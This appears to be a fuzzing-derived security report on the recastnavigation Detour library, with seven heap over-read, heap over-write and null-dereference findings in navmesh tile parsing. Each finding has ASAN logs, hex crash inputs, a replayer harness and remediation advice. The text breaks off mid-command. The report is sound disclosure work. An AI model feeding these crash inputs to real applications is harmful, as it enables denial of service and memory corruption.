# recastnavigation

**Reproduced from**: oss-fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-125, CWE-787, CWE-476
**Upstream report**: [#829](https://github.com/recastnavigation/recastnavigation/issues/829), [#830](https://github.com/recastnavigation/recastnavigation/issues/830), [#831](https://github.com/recastnavigation/recastnavigation/issues/831), [#832](https://github.com/recastnavigation/recastnavigation/issues/832), [#833](https://github.com/recastnavigation/recastnavigation/issues/833), [#834](https://github.com/recastnavigation/recastnavigation/issues/834), [#835](https://github.com/recastnavigation/recastnavigation/issues/835), [#836](https://github.com/recastnavigation/recastnavigation/issues/836), [#837](https://github.com/recastnavigation/recastnavigation/issues/837), [#838](https://github.com/recastnavigation/recastnavigation/issues/838), [#839](https://github.com/recastnavigation/recastnavigation/issues/839)
**Evidence type**: ASAN, UBSAN

---


## Finding 1: dtNavMesh::addTile heap out-of-bounds read on short input (no dataSize check when reading dtMeshHeader::magic)

- **Severity**: high
- **CWE**: CWE-125
- **Sanitizer**: AddressSanitizer
- **Location**: `Detour/Source/DetourNavMesh.cpp:919 in dtNavMesh::addTile`

**Root cause.** addTile casts the caller-supplied tile buffer straight to dtMeshHeader* and reads header->magic as the very first operation, without any dataSize validation. When the input is shorter than sizeof(dtMeshHeader) (96 bytes), this 4-byte magic read overruns the heap buffer. This POC is a single 0x44 byte; ASAN reports READ of size 4, 3 bytes out of bounds.

**Impact.** Any input shorter than 96 bytes reliably triggers a heap OOB read. Effects: 1) process abort under ASAN/UBSAN builds (DoS); 2) a 4-byte OOB read that may leak heap-adjacent data (minor info disclosure); 3) if the OOB-read magic/version happen to be valid, parsing continues and hands control to the deeper OOB read/write bugs (e.g. vuln-2).

**Remediation.** Validate dataSize >= sizeof(dtMeshHeader) at the top of addTile, and parse each data section with a bounds-checked reader that compares offsets against dataSize instead of advancing a raw pointer.

**Reproduction.**

- PoC file: `afl_crashes_r3/id:000000,sig:06,src:000008,time:3,execs:2035,op:havoc,rep:3`
- Exit code: `1`

```
=================================================================
==3111852==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x602000000050 at pc 0x5559302c7c86 bp 0x7ffff3c8d4b0 sp 0x7ffff3c8d4a8
READ of size 4 at 0x602000000050 thread T0
    #0 0x5559302c7c85 in dtNavMesh::addTile(unsigned char*, int, int, unsigned int, unsigned int*) /work:919:14
    #1 0x5559302b1b4d in main /work:25:28
    #2 0x7f19609d2d8f in __libc_start_call_main csu/../sysdeps/nptl/libc_start_call_main.h:58:16

0x602000000051 is located 0 bytes to the right of 1-byte region [0x602000000050,0x602000000051)
allocated by thread T0 here:
    #0 0x55593027421e in malloc (/work

SUMMARY: AddressSanitizer: heap-buffer-overflow /work:919:14 in dtNavMesh::addTile(unsigned char*, int, int, unsigned int, unsigned int*)
```

**Reproducer command.**

```bash
# reproducible on any machine with clang/gcc (no need for this server). Requires the RecastNavigation source, the Detour module suffices.
#
# 1) write this report POC (hex) back to disk:
python3 -c "open('poc_rca1.bin','wb').write(bytes.fromhex('44'))"
#
# 2) generate a standalone replayer (equivalent to the dbg_addtile used by this task verify):
cat > dbg_addtile.cpp <<'CPPEOF'
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <vector>
#include "DetourNavMesh.h"
int main(int argc, char** argv) {
    for (int i = 1; i < argc; ++i) {
        FILE* f = fopen(argv[i], "rb");
        if (!f) return 2;
        fseek(f, 0, SEEK_END); long n = ftell(f); rewind(f);
        std::vector<unsigned char> buf((size_t)n);
        fread(buf.data(), 1, (size_t)n, f);
        fclose(f);
        dtNavMesh mesh;
        dtNavMeshParams params;
        memset(&params, 0, sizeof(params));
        params.tileWidth = 1.0f; params.tileHeight = 1.0f;
        params.maxTiles = 8; params.maxPolys = 64;
        dtStatus is = mesh.init(&params);
        printf("=== %s (%ld B) init=%08x ", argv[i], n, is);
        unsigned char* b = (unsigned char*)malloc(n);
        memcpy(b, buf.data(), n);
        dtTileRef result = 0;
        dtStatus st = mesh.addTile(b, (int)n, 0, 0, &result);
        printf("addTile=%08x result=%08x\n", st, result);
        free(b);
    }
    return 0;
}
CPPEOF
#
# 3) compile with ASAN+UBSAN (run from the RecastNavigation root):
clang++ -std=c++11 -fno-rtti -fno-exceptions -fsanitize=address,undefined -g \
  -I Detour/Include dbg_addtile.cpp \
  Detour/Source/DetourAlloc.cpp Detour/Source/DetourAssert.cpp \
  Detour/Source/DetourCommon.cpp Detour/Source/DetourNavMesh.cpp \
  Detour/Source/DetourNavMeshBuilder.cpp Detour/Source/DetourNavMeshQuery.cpp \
  Detour/Source/DetourNode.cpp -o dbg_addtile
#
# 4) run (triggers the ASAN/UBSAN report, the process exits with a non-zero code):
./dbg_addtile poc_rca1.bin

```

---

## Finding 2: dtNavMesh::addTile out-of-bounds write into links[]: uncontrolled header.maxLinkCount yields a 4-byte heap write

- **Severity**: critical
- **CWE**: CWE-787
- **Sanitizer**: AddressSanitizer
- **Location**: `Detour/Source/DetourNavMesh.cpp:1010 in dtNavMesh::addTile`

**Root cause.** addTile advances section pointers with the bounds-free dtGetThenAdvanceBufferPointer using attacker-controlled header fields (vertCount/polyCount/maxLinkCount), pushing them past the buffer; then at line 1010 it executes tile->links[header->maxLinkCount-1].next = DT_NULL_LINK. When maxLinkCount is huge, or earlier count fields push the links pointer itself out of bounds, this is a heap OOB write (WRITE of size 4); when maxLinkCount==0 it is the negative index links[-1]. For this 260-byte POC, ASAN reports the write landing 2408 bytes past the 260-byte allocation.

**Impact.** The most severe class found: attacker-controlled header fields drive a 4-byte heap OOB write (written value fixed at DT_NULL_LINK=0xffffffff, but the position is controlled via maxLinkCount and preceding count fields). It can corrupt adjacent heap objects/metadata, causing crashes (DoS), with potential to evolve toward memory-corruption-assisted code execution (position controllable, value fixed — needs additional primitives).

**Remediation.** During parsing validate maxLinkCount >= 0 and that the links section lies fully within [data, data+dataSize) (compare section offset+size against remaining bytes); skip freelist construction when maxLinkCount==0; sanity-check all header count fields; or adopt the dataSize bounds-checking approach used in upstream OSS-Fuzz fixes.

**Reproduction.**

- PoC file: `afl_crashes_r3/id:000002,sig:06,src:000052,time:371,execs:2271,op:quick,pos:28`
- Exit code: `1`

```
=================================================================
==3111875==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x612000000c2c at pc 0x5601e204df70 bp 0x7ffce6d91630 sp 0x7ffce6d91628
WRITE of size 4 at 0x612000000c2c thread T0
    #0 0x5601e204df6f in dtNavMesh::addTile(unsigned char*, int, int, unsigned int, unsigned int*) /work:1010:43
    #1 0x5601e2036b4d in main /work:25:28

0x612000000c2c is located 2408 bytes to the right of 260-byte region [0x6120000001c0,0x6120000002c4)
allocated by thread T0 here:
    #0 0x5601e1ff921e in malloc (/work
    #1 0x5601e2036a9f in main /work:22:44

SUMMARY: AddressSanitizer: heap-buffer-overflow /work:1010:43 in dtNavMesh::addTile(unsigned char*, int, int, unsigned int, unsigned int*)
```

**Reproducer command.**

```bash
# reproducible on any machine with clang/gcc (no need for this server). Requires the RecastNavigation source, the Detour module suffices.
#
# 1) write this report POC (hex) back to disk:
python3 -c "open('poc_rca2.bin','wb').write(bytes.fromhex('56414e44070000000000000000000000000000000000000001000000d300000001000000010000000000000001000000020000000100000001000000000000409a99193f6666663f0000000000000000000000000000f0410000f0410000f0410000a0400000000000000400000000000000803f000000000000000000000000000000000000803f00000000000001000200ffffffffffff0000000000000000000000000100030000000000000000000000000000000000000000000001000000000200000000000000ffffffffffff000000000000000000000000000000ff00ffffffcdcccc3d00000000cdcccc3dcdcc4c3e00000000cdcc4c3e0000803f00000000'))"
#
# 2) generate a standalone replayer (equivalent to the dbg_addtile used by this task verify):
cat > dbg_addtile.cpp <<'CPPEOF'
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <vector>
#include "DetourNavMesh.h"
int main(int argc, char** argv) {
    for (int i = 1; i < argc; ++i) {
        FILE* f = fopen(argv[i], "rb");
        if (!f) return 2;
        fseek(f, 0, SEEK_END); long n = ftell(f); rewind(f);
        std::vector<unsigned char> buf((size_t)n);
        fread(buf.data(), 1, (size_t)n, f);
        fclose(f);
        dtNavMesh mesh;
        dtNavMeshParams params;
        memset(&params, 0, sizeof(params));
        params.tileWidth = 1.0f; params.tileHeight = 1.0f;
        params.maxTiles = 8; params.maxPolys = 64;
        dtStatus is = mesh.init(&params);
        printf("=== %s (%ld B) init=%08x ", argv[i], n, is);
        unsigned char* b = (unsigned char*)malloc(n);
        memcpy(b, buf.data(), n);
        dtTileRef result = 0;
        dtStatus st = mesh.addTile(b, (int)n, 0, 0, &result);
        printf("addTile=%08x result=%08x\n", st, result);
        free(b);
    }
    return 0;
}
CPPEOF
#
# 3) compile with ASAN+UBSAN (run from the RecastNavigation root):
clang++ -std=c++11 -fno-rtti -fno-exceptions -fsanitize=address,undefined -g \
  -I Detour/Include dbg_addtile.cpp \
  Detour/Source/DetourAlloc.cpp Detour/Source/DetourAssert.cpp \
  Detour/Source/DetourCommon.cpp Detour/Source/DetourNavMesh.cpp \
  Detour/Source/DetourNavMeshBuilder.cpp Detour/Source/DetourNavMeshQuery.cpp \
  Detour/Source/DetourNode.cpp -o dbg_addtile
#
# 4) run (triggers the ASAN/UBSAN report, the process exits with a non-zero code):
./dbg_addtile poc_rca2.bin

```

---

## Finding 3: dtNavMesh::baseOffMeshLinks out-of-bounds read: unchecked offMeshCon.poly indexes &tile->polys[con->poly]

- **Severity**: high
- **CWE**: CWE-125
- **Sanitizer**: AddressSanitizer
- **Location**: `Detour/Source/DetourNavMesh.cpp:575 in dtNavMesh::baseOffMeshLinks`

**Root cause.** baseOffMeshLinks iterates over header.offMeshConCount off-mesh connections and executes dtPoly* poly = &tile->polys[con->poly], where con->poly is an attacker-controlled field of dtOffMeshConnection, never validated against polyCount. When con->poly is large the poly pointer leaves the polys array, and subsequent calls (findNearestPolyInTile, etc.) read float/int from out-of-bounds heap objects. This is the largest crash class (25 inputs).

**Impact.** Attacker controls offMeshConCount and each offMeshCon's poly index, directly driving a heap OOB read (dtPoly is ~44 bytes). Impact: 1) process crash (DoS); 2) the OOB-read dtPoly contents (vertCount/neis/firstLink) may flow back into pathfinding and link logic, causing data-driven misbehavior; 3) potential heap-layout-dependent disclosure of adjacent heap objects.

**Remediation.** In baseOffMeshLinks (and every consumer of offMeshCon) validate con->poly < tile->header->polyCount; during parsing constrain both the offMeshCons and polys sections within [data, data+dataSize) and sanity-check offMeshConCount against polyCount.

**Reproduction.**

- PoC file: `afl_crashes_r3/id:000005,sig:06,src:000052,time:392,execs:2279,op:quick,pos:36`
- Exit code: `1`

```
==3111071==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x6120000006e0 at pc 0x563744cc8347 bp 0x7ffd17fc4770 sp 0x7ffd17fc4768
    #0 0x563744cc8346 in dtNavMesh::baseOffMeshLinks(dtMeshTile*) /work:575:36
    #1 0x563744cc2271 in dtNavMesh::addTile(unsigned char*, int, int, unsigned int, unsigned int*) /work:1023:2
    #2 0x563744caab4d in main /work:25:28

SUMMARY: AddressSanitizer: heap-buffer-overflow /work:575:36 in dtNavMesh::baseOffMeshLinks(dtMeshTile*)
```

**Reproducer command.**

```bash
# reproducible on any machine with clang/gcc (no need for this server). Requires the RecastNavigation source, the Detour module suffices.
#
# 1) write this report POC (hex) back to disk:
python3 -c "open('poc_rca3.bin','wb').write(bytes.fromhex('56414e440700000000000000000000000000000000000000010000000300000001000000590000000000000001000000020000000100000001000000000000409a99193f6666663f0000000000000000000000000000f0410000f0410000f0410000a0400000000000000400000000000000803f000000000000000000000000000000000000803f00000000000001000200ffffffffffff0000000000000000000000000100030000000000000000000000000000000000000000000001000000000200000000000000ffffffffffff000000000000000000000000000000ff00ffffffcdcccc3d00000000cdcccc3dcdcc4c3e00000000cdcc4c3e0000803f00000000'))"
#
# 2) generate a standalone replayer (equivalent to the dbg_addtile used by this task verify):
cat > dbg_addtile.cpp <<'CPPEOF'
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <vector>
#include "DetourNavMesh.h"
int main(int argc, char** argv) {
    for (int i = 1; i < argc; ++i) {
        FILE* f = fopen(argv[i], "rb");
        if (!f) return 2;
        fseek(f, 0, SEEK_END); long n = ftell(f); rewind(f);
        std::vector<unsigned char> buf((size_t)n);
        fread(buf.data(), 1, (size_t)n, f);
        fclose(f);
        dtNavMesh mesh;
        dtNavMeshParams params;
        memset(&params, 0, sizeof(params));
        params.tileWidth = 1.0f; params.tileHeight = 1.0f;
        params.maxTiles = 8; params.maxPolys = 64;
        dtStatus is = mesh.init(&params);
        printf("=== %s (%ld B) init=%08x ", argv[i], n, is);
        unsigned char* b = (unsigned char*)malloc(n);
        memcpy(b, buf.data(), n);
        dtTileRef result = 0;
        dtStatus st = mesh.addTile(b, (int)n, 0, 0, &result);
        printf("addTile=%08x result=%08x\n", st, result);
        free(b);
    }
    return 0;
}
CPPEOF
#
# 3) compile with ASAN+UBSAN (run from the RecastNavigation root):
clang++ -std=c++11 -fno-rtti -fno-exceptions -fsanitize=address,undefined -g \
  -I Detour/Include dbg_addtile.cpp \
  Detour/Source/DetourAlloc.cpp Detour/Source/DetourAssert.cpp \
  Detour/Source/DetourCommon.cpp Detour/Source/DetourNavMesh.cpp \
  Detour/Source/DetourNavMeshBuilder.cpp Detour/Source/DetourNavMeshQuery.cpp \
  Detour/Source/DetourNode.cpp -o dbg_addtile
#
# 4) run (triggers the ASAN/UBSAN report, the process exits with a non-zero code):
./dbg_addtile poc_rca3.bin

```

---

## Finding 4: Out-of-bounds pointers from addTile parsing flow into DetourCommon vector/quantization math (dtVsub/dtVcopy/dtOverlapQuantBounds/dtDistancePtSegSqr2D)

- **Severity**: high
- **CWE**: CWE-125
- **Sanitizer**: AddressSanitizer
- **Location**: `Detour/Include/DetourCommon.h:141/192/358, Detour/Source/DetourCommon.cpp:172`

**Root cause.** The verts/detailVerts/polys pointers produced by addTile are already out of bounds because the preceding count fields (vertCount/polyCount) are attacker-controlled; the call chain baseOffMeshLinks→findNearestPolyInTile→closestPointOnPoly→getPolyHeight→dtClosestHeightPointTriangle then passes those OOB pointers into dtVsub(141)/dtVcopy(192)/dtOverlapQuantBounds(358)/dtDistancePtSegSqr2D(172), which read float/unsigned short data beyond the buffer.

**Impact.** Out-of-bounds float/quantized reads. Impact: 1) process crash (DoS); 2) OOB-read float values enter nearest-poly/nearest-point math and may be reflected in coordinates returned to the caller, giving a limited info leak; 3) extreme offsets can SEGV.

**Remediation.** The root cause is still the missing bounds validation in addTile's parsing: guarantee verts/detailVerts/polys pointers and their lengths (count*stride) stay within [data, data+dataSize). Also cap and sanity-check vertCount/detailVertCount and related fields.

**Reproduction.**

- PoC file: `afl_crashes_r3/id:000014,sig:06,src:000052,time:488,execs:2432,op:quick,pos:189`
- Exit code: `1`

```
==3111084==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x612000000e50 at pc 0x55648891ef84 bp 0x7ffff41616b0 sp 0x7ffff41616a8
    #0 0x55648891ef83 in dtVsub(float*, float const*, float const*) /work:141:12
    #1 0x55648891c034 in dtClosestHeightPointTriangle(float const*, float const*, float const*, float const*, float&) /work:209:2
    #2 0x556488936b9b in dtNavMesh::getPolyHeight(dtMeshTile const*, dtPoly const*, float const*, float*) const /work:717:7
    #3 0x556488937d06 in dtNavMesh::closestPointOnPoly(unsigned int, float const*, float*, bool*) const /work:741:6

SUMMARY: AddressSanitizer: heap-buffer-overflow /work:141:12 in dtVsub(float*, float const*, float const*)
```

**Reproducer command.**

```bash
# reproducible on any machine with clang/gcc (no need for this server). Requires the RecastNavigation source, the Detour module suffices.
#
# 1) write this report POC (hex) back to disk:
python3 -c "open('poc_rca4.bin','wb').write(bytes.fromhex('56414e440700000000000000000000000000000000000000010000000300000001000000010000000000000001000000020000000100000001000000000000409a99193f6666663f0000000000000000000000000000f0410000f0410000f0410000a0400000000000000400000000000000803f000000000000000000000000000000000000803f00000000000001000200ffffffffffff00000000000000000000000001000300000000000000000000000000000000000000000000c0000000000200000000000000ffffffffffff000000000000000000000000000000ff00ffffffcdcccc3d00000000cdcccc3dcdcc4c3e00000000cdcc4c3e0000803f00000000'))"
#
# 2) generate a standalone replayer (equivalent to the dbg_addtile used by this task verify):
cat > dbg_addtile.cpp <<'CPPEOF'
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <vector>
#include "DetourNavMesh.h"
int main(int argc, char** argv) {
    for (int i = 1; i < argc; ++i) {
        FILE* f = fopen(argv[i], "rb");
        if (!f) return 2;
        fseek(f, 0, SEEK_END); long n = ftell(f); rewind(f);
        std::vector<unsigned char> buf((size_t)n);
        fread(buf.data(), 1, (size_t)n, f);
        fclose(f);
        dtNavMesh mesh;
        dtNavMeshParams params;
        memset(&params, 0, sizeof(params));
        params.tileWidth = 1.0f; params.tileHeight = 1.0f;
        params.maxTiles = 8; params.maxPolys = 64;
        dtStatus is = mesh.init(&params);
        printf("=== %s (%ld B) init=%08x ", argv[i], n, is);
        unsigned char* b = (unsigned char*)malloc(n);
        memcpy(b, buf.data(), n);
        dtTileRef result = 0;
        dtStatus st = mesh.addTile(b, (int)n, 0, 0, &result);
        printf("addTile=%08x result=%08x\n", st, result);
        free(b);
    }
    return 0;
}
CPPEOF
#
# 3) compile with ASAN+UBSAN (run from the RecastNavigation root):
clang++ -std=c++11 -fno-rtti -fno-exceptions -fsanitize=address,undefined -g \
  -I Detour/Include dbg_addtile.cpp \
  Detour/Source/DetourAlloc.cpp Detour/Source/DetourAssert.cpp \
  Detour/Source/DetourCommon.cpp Detour/Source/DetourNavMesh.cpp \
  Detour/Source/DetourNavMeshBuilder.cpp Detour/Source/DetourNavMeshQuery.cpp \
  Detour/Source/DetourNode.cpp -o dbg_addtile
#
# 4) run (triggers the ASAN/UBSAN report, the process exits with a non-zero code):
./dbg_addtile poc_rca4.bin

```

---

## Finding 5: dtNavMesh::connectExtOffMeshLinks OOB read / SEGV: unchecked targetCon->poly

- **Severity**: high
- **CWE**: CWE-125
- **Sanitizer**: AddressSanitizer
- **Location**: `Detour/Source/DetourNavMesh.cpp:474 in dtNavMesh::connectExtOffMeshLinks`

**Root cause.** connectExtOffMeshLinks executes dtPoly* targetPoly = &target->polys[targetCon->poly] when handling off-mesh neighbour links, where targetCon->poly is an attacker-controlled field never validated. A large poly value pushes the pointer past the polys array into unmapped memory; ASAN reports SEGV READ.

**Impact.** OOB read triggers SEGV (process crash / DoS) with a low bar: a valid tile plus a malicious offMeshCon.poly.

**Remediation.** Validate targetCon->poly < target->header->polyCount in connectExtOffMeshLinks (and connectIntLinks/baseOffMeshLinks); constrain the offMeshCons and polys sections within [data, data+dataSize) during parsing.

**Reproduction.**

- PoC file: `afl_crashes_r3/id:000060,sig:06,src:000208,time:6387,execs:7287,op:havoc,rep:4`
- Exit code: `1`

```
==3111111==ERROR: AddressSanitizer: SEGV on unknown address 0x612000100264 (pc 0x562311da9544 bp 0x7ffc6dc96a30 sp 0x7ffc6dc96660 T0)
    #0 0x562311da9544 in dtNavMesh::connectExtOffMeshLinks(dtMeshTile*, dtMeshTile*, int) /work:474:29
    #1 0x562311da5290 in dtNavMesh::addTile(unsigned char*, int, int, unsigned int, unsigned int*) /work:1024:2
    #2 0x562311d8db4d in main /work:25:28

SUMMARY: AddressSanitizer: SEGV /work:474:29 in dtNavMesh::connectExtOffMeshLinks(dtMeshTile*, dtMeshTile*, int)
```

**Reproducer command.**

```bash
# reproducible on any machine with clang/gcc (no need for this server). Requires the RecastNavigation source, the Detour module suffices.
#
# 1) write this report POC (hex) back to disk:
python3 -c "open('poc_rca5.bin','wb').write(bytes.fromhex('56414e44070000000000007fff000001000000007fff0000010000000000000000000000000000000000000000000000000000000400000000000000000000000000000100000000000000000000010000000300008004000000000000000000000000000000000000000001000000000000409a99193f6666663f0000000000000000000000000000f0410000f040e500f041414141414141414141414141414141414141414141414141414141000000010002000000000000030092929292929292929292929292929292929292929292929292929292929292000000003f0000000000000100028000ffffffffff0000000000001027000000000000000100000300000000000000000000000000110000ffffffec000000000000000b0000000000000000000000000000000000000000'))"
#
# 2) generate a standalone replayer (equivalent to the dbg_addtile used by this task verify):
cat > dbg_addtile.cpp <<'CPPEOF'
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <vector>
#include "DetourNavMesh.h"
int main(int argc, char** argv) {
    for (int i = 1; i < argc; ++i) {
        FILE* f = fopen(argv[i], "rb");
        if (!f) return 2;
        fseek(f, 0, SEEK_END); long n = ftell(f); rewind(f);
        std::vector<unsigned char> buf((size_t)n);
        fread(buf.data(), 1, (size_t)n, f);
        fclose(f);
        dtNavMesh mesh;
        dtNavMeshParams params;
        memset(&params, 0, sizeof(params));
        params.tileWidth = 1.0f; params.tileHeight = 1.0f;
        params.maxTiles = 8; params.maxPolys = 64;
        dtStatus is = mesh.init(&params);
        printf("=== %s (%ld B) init=%08x ", argv[i], n, is);
        unsigned char* b = (unsigned char*)malloc(n);
        memcpy(b, buf.data(), n);
        dtTileRef result = 0;
        dtStatus st = mesh.addTile(b, (int)n, 0, 0, &result);
        printf("addTile=%08x result=%08x\n", st, result);
        free(b);
    }
    return 0;
}
CPPEOF
#
# 3) compile with ASAN+UBSAN (run from the RecastNavigation root):
clang++ -std=c++11 -fno-rtti -fno-exceptions -fsanitize=address,undefined -g \
  -I Detour/Include dbg_addtile.cpp \
  Detour/Source/DetourAlloc.cpp Detour/Source/DetourAssert.cpp \
  Detour/Source/DetourCommon.cpp Detour/Source/DetourNavMesh.cpp \
  Detour/Source/DetourNavMeshBuilder.cpp Detour/Source/DetourNavMeshQuery.cpp \
  Detour/Source/DetourNode.cpp -o dbg_addtile
#
# 4) run (triggers the ASAN/UBSAN report, the process exits with a non-zero code):
./dbg_addtile poc_rca5.bin

```

---

## Finding 6: dtVlerp null-pointer dereference: invalid header yields a null detail-vertex pointer that is then dereferenced

- **Severity**: high
- **CWE**: CWE-476
- **Sanitizer**: AddressSanitizer
- **Location**: `Detour/Include/DetourCommon.h:119 in dtVlerp`

**Root cause.** Header fields (detailVertCount/detailTriCount etc.) drive addTile to leave detailVerts/detailTris null or OOB; the chain baseOffMeshLinks→findNearestPolyInTile→closestPointOnPoly→closestPointOnDetailEdges then passes a null pointer into dtVlerp, which dereferences v1[0] at address 0x0 (UBSAN: load of null pointer; ASAN: SEGV at the zero page) in DetourCommon.h:119.

**Impact.** Null-pointer dereference causes SEGV (process crash / DoS). Attacker can trigger it reliably with crafted header fields.

**Remediation.** Add null checks for detailVerts/detailTris pointers in addTile parsing and in the getPolyHeight/closestPointOnDetailEdges paths; only enter detail-mesh math when detailVertCount>0.

**Reproduction.**

- PoC file: `afl_crashes_r3/id:000012,sig:04,src:000052,time:452,execs:2378,op:quick,pos:135`
- Exit code: `1`

```
AddressSanitizer:DEADLYSIGNAL
=================================================================
==3112179==ERROR: AddressSanitizer: SEGV on unknown address 0x000000000000 (pc 0x564cbb5c968d bp 0x7fffce0708d0 sp 0x7fffce0707f0 T0)
==3112179==The signal is caused by a READ memory access.
==3112179==Hint: address points to the zero page.
    #0 0x564cbb5c968d in dtVlerp(float*, float const*, float const*, float) /work:119:12
    #1 0x564cbb5bea34 in (anonymous namespace)::closestPointOnDetailEdges(dtMeshTile const*, dtPoly const*, float const*, float*, bool) /work:679:2
    #2 0x564cbb5bf125 in dtNavMesh::closestPointOnPoly(unsigned int, float const*, float*, bool*) const /work:763:2
    #3 0x564cbb5bb71d in dtNavMesh::findNearestPolyInTile(dtMeshTile const*, float const*, float const*, float*) const /work:788:3

SUMMARY: AddressSanitizer: SEGV /work:119:12 in dtVlerp(float*, float const*, float const*, float)
(UBSAN variant: runtime error: load of null pointer of type 'const float')
```

**Reproducer command.**

```bash
# reproducible on any machine with clang/gcc (no need for this server). Requires the RecastNavigation source, the Detour module suffices.
#
# 1) write this report POC (hex) back to disk:
python3 -c "open('poc_rca6.bin','wb').write(bytes.fromhex('56414e440700000000000000000000000000000000000000010000000300000001000000010000000000000001000000020000000100000001000000000000409a99193f6666663f0000000000000000000000000000f0410000f0410000f0410000a0400000000000000400000000000000803f00000000000000000000000000000000000080cc00000000000001000200ffffffffffff0000000000000000000000000100030000000000000000000000000000000000000000000001000000000200000000000000ffffffffffff000000000000000000000000000000ff00ffffffcdcccc3d00000000cdcccc3dcdcc4c3e00000000cdcc4c3e0000803f00000000'))"
#
# 2) generate a standalone replayer (equivalent to the dbg_addtile used by this task verify):
cat > dbg_addtile.cpp <<'CPPEOF'
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <vector>
#include "DetourNavMesh.h"
int main(int argc, char** argv) {
    for (int i = 1; i < argc; ++i) {
        FILE* f = fopen(argv[i], "rb");
        if (!f) return 2;
        fseek(f, 0, SEEK_END); long n = ftell(f); rewind(f);
        std::vector<unsigned char> buf((size_t)n);
        fread(buf.data(), 1, (size_t)n, f);
        fclose(f);
        dtNavMesh mesh;
        dtNavMeshParams params;
        memset(&params, 0, sizeof(params));
        params.tileWidth = 1.0f; params.tileHeight = 1.0f;
        params.maxTiles = 8; params.maxPolys = 64;
        dtStatus is = mesh.init(&params);
        printf("=== %s (%ld B) init=%08x ", argv[i], n, is);
        unsigned char* b = (unsigned char*)malloc(n);
        memcpy(b, buf.data(), n);
        dtTileRef result = 0;
        dtStatus st = mesh.addTile(b, (int)n, 0, 0, &result);
        printf("addTile=%08x result=%08x\n", st, result);
        free(b);
    }
    return 0;
}
CPPEOF
#
# 3) compile with ASAN+UBSAN (run from the RecastNavigation root):
clang++ -std=c++11 -fno-rtti -fno-exceptions -fsanitize=address,undefined -g \
  -I Detour/Include dbg_addtile.cpp \
  Detour/Source/DetourAlloc.cpp Detour/Source/DetourAssert.cpp \
  Detour/Source/DetourCommon.cpp Detour/Source/DetourNavMesh.cpp \
  Detour/Source/DetourNavMeshBuilder.cpp Detour/Source/DetourNavMeshQuery.cpp \
  Detour/Source/DetourNode.cpp -o dbg_addtile
#
# 4) run (triggers the ASAN/UBSAN report, the process exits with a non-zero code):
./dbg_addtile poc_rca6.bin

```

---

## Finding 7: dtNavMesh::connectIntLinks out-of-bounds read: poly vertex index / neis array out of bounds

- **Severity**: high
- **CWE**: CWE-125
- **Sanitizer**: AddressSanitizer
- **Location**: `Detour/Source/DetourNavMesh.cpp:547 in dtNavMesh::connectIntLinks`

**Root cause.** connectIntLinks walks poly->vertCount edges per poly and reads poly->neis[j]; the poly vertCount and the verts/neis array lengths are both derived from attacker-controlled header fields (vertCount/polyCount) without cross-validation, so neis[j] or verts[i] reads go out of bounds (UBSAN: index out of bounds; ASAN: heap-buffer-overflow READ at 547:8).

**Impact.** Heap OOB read that may read heap content adjacent to verts/neis. Impact: process crash (DoS) and potential heap information disclosure (the leaked adjacency/coordinate data can influence subsequent link construction).

**Remediation.** In connectIntLinks, validate poly->vertCount against tile->header->vertCount and ensure poly->neis/verts indices are within the real array length; constrain verts/polys section lengths within [data, data+dataSize) during parsing.

**Reproduction.**

- PoC file: `afl_crashes_r3/id:000013,sig:04,src:000052,time:473,execs:2409,op:quick,pos:166`
- Exit code: `1`

```
==3111124==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x612000000350 at pc 0x55bc646adbdc bp 0x7ffe16016020 sp 0x7ffe16016018
    #0 0x55bc646adbdb in dtNavMesh::connectIntLinks(dtMeshTile*) /work:547:8
    #1 0x55bc646a825e in dtNavMesh::addTile(unsigned char*, int, int, unsigned int, unsigned int*) /work:1020:2
    #2 0x55bc64690b4d in main /work:25:28

SUMMARY: AddressSanitizer: heap-buffer-overflow /work:547:8 in dtNavMesh::connectIntLinks(dtMeshTile*)
```

**Reproducer command.**

```bash
# reproducible on any machine with clang/gcc (no need for this server). Requires the RecastNavigation source, the Detour module suffices.
#
# 1) write this report POC (hex) back to disk:
python3 -c "open('poc_rca7.bin','wb').write(bytes.fromhex('56414e440700000000000000000000000000000000000000010000000300000001000000010000000000000001000000020000000100000001000000000000409a99193f6666663f0000000000000000000000000000f0410000f0410000f0410000a0400000000000000400000000000000803f000000000000000000000000000000000000803f00000000000001000200ffffffffffff00000000000000000000000001007d0000000000000000000000000000000000000000000001000000000200000000000000ffffffffffff000000000000000000000000000000ff00ffffffcdcccc3d00000000cdcccc3dcdcc4c3e00000000cdcc4c3e0000803f00000000'))"
#
# 2) generate a standalone replayer (equivalent to the dbg_addtile used by this task verify):
cat > dbg_addtile.cpp <<'CPPEOF'
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <vector>
#include "DetourNavMesh.h"
int main(int argc, char** argv) {
    for (int i = 1; i < argc; ++i) {
        FILE* f = fopen(argv[i], "rb");
        if (!f) return 2;
        fseek(f, 0, SEEK_END); long n = ftell(f); rewind(f);
        std::vector<unsigned char> buf((size_t)n);
        fread(buf.data(), 1, (size_t)n, f);
        fclose(f);
        dtNavMesh mesh;
        dtNavMeshParams params;
        memset(&params, 0, sizeof(params));
        params.tileWidth = 1.0f; params.tileHeight = 1.0f;
        params.maxTiles = 8; params.maxPolys = 64;
        dtStatus is = mesh.init(&params);
        printf("=== %s (%ld B) init=%08x ", argv[i], n, is);
        unsigned char* b = (unsigned char*)malloc(n);
        memcpy(b, buf.data(), n);
        dtTileRef result = 0;
        dtStatus st = mesh.addTile(b, (int)n, 0, 0, &result);
        printf("addTile=%08x result=%08x\n", st, result);
        free(b);
    }
    return 0;
}
CPPEOF
#
# 3) compile with ASAN+UBSAN (run from the RecastNavigation root):
clang++ -std=c++11 -fno-rtti -fno-exceptions -fsanitize=address,undefined -g \
  -I Detour/Include dbg_addtile.cpp \
  Detour/Source/DetourAlloc.cpp Detour/Source/DetourAssert.cpp \
  Detour/Source/DetourCommon.cpp Detour/Source/DetourNavMesh.cpp \
  Detour/Source/DetourNavMeshBuilder.cpp Detour/Source/DetourNavMeshQuery.cpp \
